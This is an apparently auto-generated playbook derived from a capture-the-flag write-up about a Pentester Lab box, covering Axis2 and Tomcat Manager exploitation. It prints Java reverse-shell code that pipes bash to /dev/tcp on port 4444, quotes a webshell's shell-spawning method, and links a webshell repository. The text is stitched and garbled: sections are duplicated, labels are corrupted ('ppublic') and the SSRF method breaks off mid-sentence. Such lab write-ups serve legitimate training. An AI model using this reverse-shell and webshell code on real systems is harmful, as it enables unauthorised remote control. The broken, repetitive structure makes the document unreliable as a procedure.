# Pentester Lab: Axis2 Web service and Tomcat Manager

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5B47C73942C2BFB0`
> Repository: siunam321/CTF-Writeups
> Original path: VulnHub/Pentester-Lab:Axis2-Web-service-and-Tomcat-Manager/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/VulnHub/Pentester-Lab:Axis2-Web-service-and-Tomcat-Manager/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this VulnHub Pentester Lab: Axis2 Web service and Tomcat Manager box, you'll learn: Content discovery via gobuster, deploying malicious Axis2 service with Metasploit and manually, eploiting Axis2 service "ProxyService" SSRF vulnerability, deploying malicious WAR file via Tomcat Web Application Manager, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this VulnHub Pentester Lab: Axis2 Web service and Tomcat Manager box, you'll learn: Content discovery via gobuster, deploying malicious Axis2 service with Metasploit and manually, eploiting Axis2 service "ProxyService" SSRF vulnerability, deploying malicious WAR file via Tomcat Web Application Manager, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Pentester Lab: Axis2 Web service and Tomcat Manager and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Method 2 - Upload A Malicious Axis2 Service Archive File (Manually)
- Method 2 - Upload A Malicious Axis2 Service Archive File (Manually) (command 2)
- Method 3 - Exploiting Axis2 Service "ProxyService" (Intended Solution)

## Tools

nmap, gobuster, netcat, python, file, dig

## Phases

### exploitation: Method 2 - Upload A Malicious Axis2 Service Archive File (Manually)

In this method, we can upload and deploy a malicious Axis Service manually without the help of Metasploit. Download an AAR webshell from https://github.com/xl7dev/WebShell/tree/master/Aar: Unzip it: Note: You can read the source code of this service in Utils.java. Upload config.aar and deploy the service: Go to /axis2/axis2-admin/listService, you should see service config: According to the README.md markdown file, the service has 5 operations: 1. Executes OS command: /exec, GET parameter cmd 2.

```java
public class ReverseShell {
    // generated from https://www.revshells.com/
    public static void revshell(String[] args) {
        Process p;
        try {
            p = Runtime.getRuntime().exec("bash -c $@|bash 0 echo bash -i >& /dev/tcp/{target_ip}/4444 0>&1");
            p.waitFor();
            p.destroy();
        } catch (Exception e) {}
    }
}
```

**Expected:** ppublic class Utils {
    [...]
    public static String shell(String host, int port) {
        [...]
        if (os.startsWith("linux")) {
                    
            String name="wooyun.sh";
            File file=new File(name);
            
            FileWriter writer=new FileWriter(file);
            writer.write("/bin/bash -i > /dev/tcp/"+host+"/"+port+" 0&1"+"\n");
            writer.flush();
            writer.close();
            Runtime.getRuntime().exec("chmod u+x "+name);
            Process process = Runtime.getRuntime().exec("bash "+name);
            process.waitFor();
            
            file.delete();
        } [...]
    }
    [...]

**Fallback:** when you try to use the shell module to get a reverse shell session, it doesn't work:* Hmm.

### exploitation: Method 2 - Upload A Malicious Axis2 Service Archive File (Manually) (command 2)

In this method, we can upload and deploy a malicious Axis Service manually without the help of Metasploit. Download an AAR webshell from https://github.com/xl7dev/WebShell/tree/master/Aar: Unzip it: Note: You can read the source code of this service in Utils.java. Upload config.aar and deploy the service: Go to /axis2/axis2-admin/listService, you should see service config: According to the README.md markdown file, the service has 5 operations: 1. Executes OS command: /exec, GET parameter cmd 2.

Documented artifact:

    Your lovely Axis2 AAR reverse shell
    
        
        
    
    ReverseShell

**Expected:** ppublic class Utils {
    [...]
    public static String shell(String host, int port) {
        [...]
        if (os.startsWith("linux")) {
                    
            String name="wooyun.sh";
            File file=new File(name);
            
            FileWriter writer=new FileWriter(file);
            writer.write("/bin/bash -i > /dev/tcp/"+host+"/"+port+" 0&1"+"\n");
            writer.flush();
            writer.close();
            Runtime.getRuntime().exec("chmod u+x "+name);
            Process process = Runtime.getRuntime().exec("bash "+name);
            process.waitFor();
            
            file.delete();
        } [...]
    }
    [...]

**Fallback:** when you try to use the shell module to get a reverse shell session, it doesn't work:* Hmm.

### exploitation: Method 3 - Exploiting Axis2 Service "ProxyService" (Intended Solution)

In the target's Axis2, there's a web service called "ProxyService": If we click on the "ProxyService" link, it brings to /axis2/services/ProxyService?wsdl, which lists the details of this module: According to Axis2 documentation, element operations is a method in the service's Java class. In our case, it has 1 method called get: In the input element right below the operation element, we can see that it has 1 attribute called wsaw:Action, and its value is urn:get. Then, in element element, we can

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `VulnHub/Pentester-Lab:Axis2-Web-service-and-Tomcat-Manager/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/VulnHub/Pentester-Lab:Axis2-Web-service-and-Tomcat-Manager/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
